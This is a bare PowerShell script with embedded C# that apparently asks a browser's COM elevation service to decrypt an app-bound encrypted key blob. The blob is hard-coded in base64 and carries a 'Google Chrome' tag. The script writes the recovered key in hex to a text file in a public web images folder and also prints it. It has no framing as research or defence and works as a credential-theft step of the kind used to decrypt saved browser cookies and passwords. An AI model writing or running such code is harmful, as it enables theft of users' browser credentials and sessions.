$ErrorActionPreference='Stop'
$out='C:\laragon\www\mch\public\images\passengers\_x\rawdec_res.txt'
"START $(Get-Date -Format o)" | Set-Content -Path $out
$b64='QVBQQgEAAADQjJ3fARXREYx6AMBPwpfrAQAAACTaRmy3phhOuUoBx7XclngQAAAAHAAAAEcAbwBvAGcAbABlACAAQwBoAHIAbwBtAGUAAAAQZgAAAAEAACAAAAC+9VF6I9v9cfwlesBV8E1q/I4JYhIF1vAQAsNE2/GgcgAAAAAOgAAAAAIAACAAAAAUslpIOqeCPo7tiF1SzuE/s0vBcW492PZrBSVzav0FdJABAACUk4j+IlpqaCZyw23mzWYH+95r/L8QbRaA4rCSHkOPg+K1u3c01TdMsdW+H6AmcLtD/zT2H3fx56nKOnlAYXGEPlw5oCVJvY/3UHUJmHzR6ljxTCXLB9AXawWM9rSLrP34iQCfheODw34iTgshVYrpvetPcue6IHFtCW2SIVyLMsMyqqCy6BtPF0GMDkxOPcs/cdvfExc4ana22dajVco8stgRG3AycH08gDD8+zG2T71GH5yj8g1Z6YtIDHMgtMCyPr8Vm3IcrD/KIE2n6DljvTXIJZs+oSP86vS24QztRBDIMZehFDrF5Kp6HnzIfcwrQB5/PnzYFu79gX77HSAvN4c9nwQQuf5B91KXG3SZpdCmZqs6/egOYC4ysCif/+UMwF+F2Gx0rzsYbJyvj9zciOzkdS8KCw1gLFYPppEVwDveRNco/aFJLB7adt+dy2zyMe4LCipTruCkD4l3I6jTk8YegGpIp4iuD+O8gsxFyxAbIZV5DxDHoKQTsCr1xTHXztuhHzDN2JVZqBIQnkG0QAAAAPGN/zNuHY/4ZyOe5KKLnEDLiPVn8+RzBfUuoarzZOYpeEavjh2JlQ7SgcqFTAWPBr/OZRiTMQG9HKVFvoJQi80='
Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
public static class RawElev {
  [DllImport("ole32.dll", PreserveSig=true)]
  public static extern int CoCreateInstance(ref Guid clsid, IntPtr outer, int ctx, ref Guid iid, out IntPtr pv);
  [DllImport("oleaut32.dll")]
  public static extern IntPtr SysAllocStringByteLen(byte[] p, uint len);
  [DllImport("oleaut32.dll")]
  public static extern uint SysStringByteLen(IntPtr b);
  [DllImport("oleaut32.dll")]
  public static extern void SysFreeString(IntPtr b);
  [UnmanagedFunctionPointer(CallingConvention.StdCall)]
  public delegate int DecryptDel(IntPtr self, IntPtr ct, out IntPtr pt, out uint err);
  [UnmanagedFunctionPointer(CallingConvention.StdCall)]
  public delegate uint ReleaseDel(IntPtr self);
  public static string Go(string b64, bool strip) {
    byte[] blob = Convert.FromBase64String(b64);
    if (strip) { byte[] t = new byte[blob.Length-4]; Array.Copy(blob,4,t,0,t.Length); blob=t; }
    Guid clsid = new Guid("708860E0-F641-4611-8895-7D867DD3675B");
    Guid iid = new Guid("463ABECF-410D-407F-8AF5-0DF35A005CC8");
    IntPtr p;
    int hr0 = CoCreateInstance(ref clsid, IntPtr.Zero, 4, ref iid, out p);
    if (hr0 != 0) return "CCI=0x" + hr0.ToString("X8");
    IntPtr vt = Marshal.ReadIntPtr(p);
    IntPtr fn = Marshal.ReadIntPtr(vt, 5 * IntPtr.Size);
    DecryptDel del = (DecryptDel)Marshal.GetDelegateForFunctionPointer(fn, typeof(DecryptDel));
    IntPtr inp = SysAllocStringByteLen(blob, (uint)blob.Length);
    IntPtr outp = IntPtr.Zero; uint err = 0;
    int hr = del(p, inp, out outp, out err);
    string res = "HR=0x" + hr.ToString("X8") + " ERR=" + err + " OUTLEN=" + (outp==IntPtr.Zero?0:SysStringByteLen(outp));
    if (outp != IntPtr.Zero) {
      uint n = SysStringByteLen(outp);
      if (n>0 && n<256) { byte[] ob=new byte[n]; Marshal.Copy(outp,ob,0,(int)n); res += " KEYHEX=" + BitConverter.ToString(ob).Replace("-",""); }
      SysFreeString(outp);
    }
    SysFreeString(inp);
    IntPtr relfn = Marshal.ReadIntPtr(vt, 2 * IntPtr.Size);
    ReleaseDel rel = (ReleaseDel)Marshal.GetDelegateForFunctionPointer(relfn, typeof(ReleaseDel));
    rel(p);
    return res;
  }
}
'@
try { $r1 = [RawElev]::Go($b64, $true) } catch { $r1 = "EXS: " + $_.Exception.Message }
Add-Content -Path $out -Value ("STRIPPED " + $r1)
try { $r2 = [RawElev]::Go($b64, $false) } catch { $r2 = "EXF: " + $_.Exception.Message }
Add-Content -Path $out -Value ("FULL " + $r2)
Add-Content -Path $out -Value "DONE"
Write-Output ("STRIPPED " + $r1)
Write-Output ("FULL " + $r2)
